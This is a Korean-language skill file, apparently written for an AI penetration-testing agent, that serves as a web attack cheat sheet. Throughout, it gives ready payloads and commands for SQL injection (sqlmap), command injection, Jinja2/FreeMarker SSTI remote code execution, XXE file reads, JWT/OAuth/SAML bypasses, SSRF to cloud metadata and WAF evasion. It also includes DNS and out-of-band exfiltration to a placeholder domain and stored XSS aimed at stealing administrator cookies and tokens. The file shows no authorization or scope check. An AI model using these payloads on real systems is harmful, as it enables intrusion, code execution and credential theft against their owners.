---
name: web-attack-methods
description: "Web 애플리케이션의 인젝션, 인증 우회, 서버 측 및 프런트엔드 취약점 테스트 시 호출 — SQLi/명령어 주입/SSTI/XXE/SSRF/XSS/파일 업로드/LFI/역직렬화/JWT/OAuth/SAML/NoSQL의 검증 기법과 우회 체크리스트. 의도가 「인젝션 테스트/권한 우회 테스트/인증 우회/shell 전송/파일 읽기」일 때 사용."
tags:
  cwe: [CWE-89, CWE-78, CWE-94, CWE-79, CWE-918, CWE-22, CWE-434, CWE-502, CWE-639, CWE-287]
  attack: [T1190, T1059, T1090]
  class: [sql-injection, command-injection, ssti, xxe, ssrf, xss, file-upload, lfi, auth-bypass]
---

# Web 공격 기법 치트시트

## 사용 수칙

- 먼저 핑거프린팅(프레임워크/미들웨어/언어/파라미터 구조)한 뒤 기법을 선택; **무작정 공격하지 말 것**.
- 모든 결론에는 실제 요청+응답이 있어야 함; `http_probe`로 일괄 활성 확인, curl로 전체 응답 확보.
- SQLi는 바로 재검증 가능한 sqlmap 명령을 반드시 첨부; XSS/SSRF는 최소 payload와 응답 증거 첨부.
- 심각도는 증거에 따라 등급화: 실제 데이터/명령 응답을 얻을 수 있음=L3+일 때만 high/critical 보고.

## 인젝션

### SQL 인젝션
- 탐지: `'`, `''`, `\`, 숫자 가감(`id=1` → `id=2-1`); 에러/불리언/시간 세 경로로 상호 검증.
- 유형 판별: 숫자형 `1 AND 1=1`, 문자형 `' AND '1'='1`, 괄호형 `') AND ('1'='1`.
- 수동 확인:
  - 불리언: `' AND 1=1-- -` vs `' AND 1=2-- -` 페이지 차이;
  - 시간: `' AND SLEEP(5)-- -`(MySQL) / `';WAITFOR DELAY '0:0:5'--`(MSSQL) / `pg_sleep(5)`(PG);
  - 에러: `extractvalue(1,concat(0x7e,version()))`, `updatexml`.
- 자동화(결과는 반드시 수동으로 응답 재확인):
  ```bash
  sqlmap -u "http://target/item?id=1" --batch --level=3 --risk=2 --technique=BEUSTQ
  # 로그인 상태/파라미터 위치가 명확할 때:
  sqlmap -u "http://target/api?id=1" --cookie "SESSION=..." -p id --dbms=mysql --current-db --current-user
  # POST JSON(*로 주입 지점 표시):
  sqlmap -u "http://target/api/login" --data '{"username":"a*","password":"b"}' --headers "Content-Type: application/json"
  ```
- 우회: 주석 `/**/`, 대소문자, `%0b`, `+`/`%20` 혼용, `UNION SELECT` 컬럼 수는 `ORDER BY`로 탐색;
  WAF 시나리오는 문서 끝의 「WAF 우회」 참고.
- 승격 경로: `FILE` 권한 → OUTFILE webshell; MSSQL → `xp_cmdshell`; PG → `COPY ... PROGRAM`.

### 명령 주입
- 페이로드: `; id`, `| id`, `|| id`, `&& id`, `$(id)`, `` `id` ``, `%0a id`;
- 출력이 없을 때: 시간 기반 블라인드 `; sleep 5`, DNS 외부 전송 `; nslookup $(whoami).<oob도메인>` (interactsh 사용);
- 공백 우회: `$IFS`, `${IFS}`, `%09`; 키워드 우회: `c\at /etc/passwd`, `tac`, `nl`, `rev`;
- 결론 증거: 명령 출력 원문(whoami/id/hostname), 「의심」이라고만 보고하지 말 것.

### SSTI
- 탐지: `{{7*7}}`(Jinja2/Twig), `${7*7}`(FreeMarker/JSP EL), `#{7*7}`(Ruby), `<%= 7*7 %>`.
- Jinja2 RCE: `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`;
  FreeMarker: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`.
- 먼저 「템플릿 엔진 식별 + 표현식 평가 성공」을 보고하고, RCE는 고위험이므로 전체 명령 출력이 필요함.

### XXE
- 고전적: `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>`;
- OOB: `<!ENTITY % p SYSTEM "http://<oob>/x.dtd">%p;` (interactsh로 DNS/HTTP 수신);
- 블라인드 XXE는 DNS만으로도 파싱 성공을 증명할 수 있음; 파일 내용 읽기는 L3 증거에 해당.

### NoSQL(Mongo)
- `{"username":{"$ne":null},"password":{"$ne":null}}`, `{"$regex":"^a"}`, `{"$where":"sleep(5000)"}`;
- JSON 요청 본문과 파라미터 오염(`username[$ne]=` 형식)에 유의.

## 인증 및 권한 부여

- 인증 우회: `admin'--`, 비밀번호 재설정 시 예측 가능한 token, Host 헤더 포이즌, X-Forwarded-For로 내부망 위조;
- 접근 제어 우회(IDOR): 객체 ID 변경으로 수평적 권한 상승, `{"role":"admin"}` 대량 할당, UUID 열거 가능;
  `auth_request`로 **두 번째 신원**의 대조 요청을 구성하고, `diff_responses`로 응답 본문 비교;
- JWT: `alg:none`, RS256→HS256 혼동, 약한 키 브루트포스(`hashcat -m 16500`), `kid` 주입, `jku/x5u`를 자체 JWKS로 지정;
- OAuth/OIDC: `redirect_uri` 부분 문자열/접미사/@ 혼동, `state` 누락(CSRF), PKCE 다운그레이드, `id_token`을 일반 JWT로 취급해 공격;
- SAML: 서명 래핑(XSW), 서명 제거, 주석 절단 `admin<!---->@evil.com`;
- 401/403 우회: `/admin/`, `/Admin`, `/%2e/admin`, `/admin;`, `/admin..;/`,
  `X-Original-URL` / `X-Rewrite-URL` / `X-Forwarded-For: 127.0.0.1`.

## 서버 측

- LFI: `../../../etc/passwd`, `php://filter/convert.base64-encode/resource=index.php`,
  `data://`, `phar://`(역직렬화), 로그 포이즈닝(UA에 `<?php ...?>` 기록 → 로그 포함);
- 파일 업로드: `shell.php.jpg`, `.PHP`, `.php.`, `%00` 절단(구버전), `.htaccess` 파싱 변경,
  `GIF89a` 매직 넘버 + 코드; 업로드 성공 후 반드시 실행 응답을 확보해야 하며, 그렇지 않으면 「업로드 가능」으로만 간주;
- 역직렬화: Java(ysoserial/CC 체인), PHP(`__wakeup`/`__destruct`), Python pickle,
  .NET(`TypeConfuseDelegate`) — 먼저 sink를 찾은 뒤 체인을 선택하고, 무턱대고 gadget을 호출하지 말 것;
- Spring 특수 경로: `/actuator` 화이트리스트 + `/actuator/../api/...` 경로 순회로 인터셉터 우회;
  `X-HTTP-Method-Override` 메서드 재작성;
- SSRF: `127.0.0.1` 변형(`2130706433`, `[::1]`, `0x7f000001`), `#@`, `nip.io` 해석;
  클라우드 메타데이터 `169.254.169.254` / `metadata.google.internal`; `gopher://`로 Redis/MySQL 공격;
- 역직렬화/템플릿/업로드류 결론은 완전한 익스플로잇 체인 또는 최소 응답을 포함해야 하며, 그렇지 않으면 medium으로 강등.

## 프론트엔드

- XSS: HTML/속성/JS 컨텍스트별로 각각 구성; DOM XSS는 `innerHTML`/`document.write`/`eval` 확인;
- 저장형 XSS(고객센터/티켓/IM): 메시지가 WebSocket/STOMP를 통해 agent 패널로 들어가고 `innerHTML`로 렌더링 →
  **관리자 브라우저**에서 실행; payload 목표는 `document.cookie`, `localStorage` token이며, 외부 전송에는 interactsh 사용;
- CSP 우회: JSONP 엔드포인트, AngularJS CDN 화이트리스트, `base-uri` 누락;
- 프론트엔드 유출: sourcemap(`.js.map`), 하드코딩된 키/AK/SK, 내부 인터페이스 주소, 테스트 환경 도메인 —
  즉시 fact로 기록(자격 증명 전문)하고 후속 테스트에 포함.

## WAF / CDN 우회 요점

- 인코딩 계층: URL 이중 인코딩, Unicode, `%0b`, 청크 전송, 대소문자/주석;
- 의미 계층: 동등 함수 치환(`SLEEP`→`BENCHMARK`), 동의 파라미터, JSON 중첩;
- 인프라 계층: 원본 서버 IP 유출(과거 DNS, 인증서, 서브도메인), CDN 미커버 포트(`8080/8443`),
  `X-Forwarded-Host` 재작성;
- WAF에 의해 차단된 것이 확인되면(예: 403 페이지 특징) → 「차단 메커니즘+우회 가능성」을 기록하고, 보고서에서 취약점으로 취급하지 말 것.

## 기록 및 등급 상향

- 각 확인 지점: `record_fact`(요청/응답의 핵심 라인 포함); 영향을 확인한 후 `report_finding`하고 트래픽 증거를 바인딩;
- 같은 파라미터에 여러 기법이 실패 → 부정 결과 fact로 남겨 중복 타격 방지;
- 심각도를 올리려면 반드시 「실제 영향」을 제시: 명령 출력, 파일 내용, 권한을 넘어 읽은 타인 데이터;
  오류/지연만 있으면 → 최대 medium이며 이용 조건을 명시.

## 프런트엔드 빌드 산출물 유출(SPA/Vue/React)

- sourcemap 유출: `//# sourceMappingURL=x.js.map` → `.map` 가져오기 → `sourcesContent`
  = 원본 소스 전체(컴포넌트/인터페이스/키). 플랫폼 도구 **`js_audit`** 원클릭 전체 체인(참고:
  api-recon 동명 섹션); 수동 버전: `curl -s <js>` 끝부분에서 힌트 찾기 → `curl <js>.map | jq -r '.sources[]'`.
- chunk 인터페이스 추출: bundle 안의 `"/prod-api/..."`, `baseURL`, `axios.create`,
  vue-router `path:"/..."`를 전부 뽑아 인터페이스 목록으로 사용(비공개 인터페이스 = 새로운 공격 표면).
- 키 스캔: `LTAI`(알리바바 클라우드 AK), `AKIA`(AWS), `-----BEGIN PRIVATE KEY`,
  `eyJ`(JWT), `accessKey/secretKey/appSecret` 키-값 쌍——적중하고 호출까지 되면 = critical.
- 등급: 순수 소스 구조 복원 = high(CWE-540); 사용 가능한 키/비공개 인터페이스 포함 = 영향에 따라 critical.
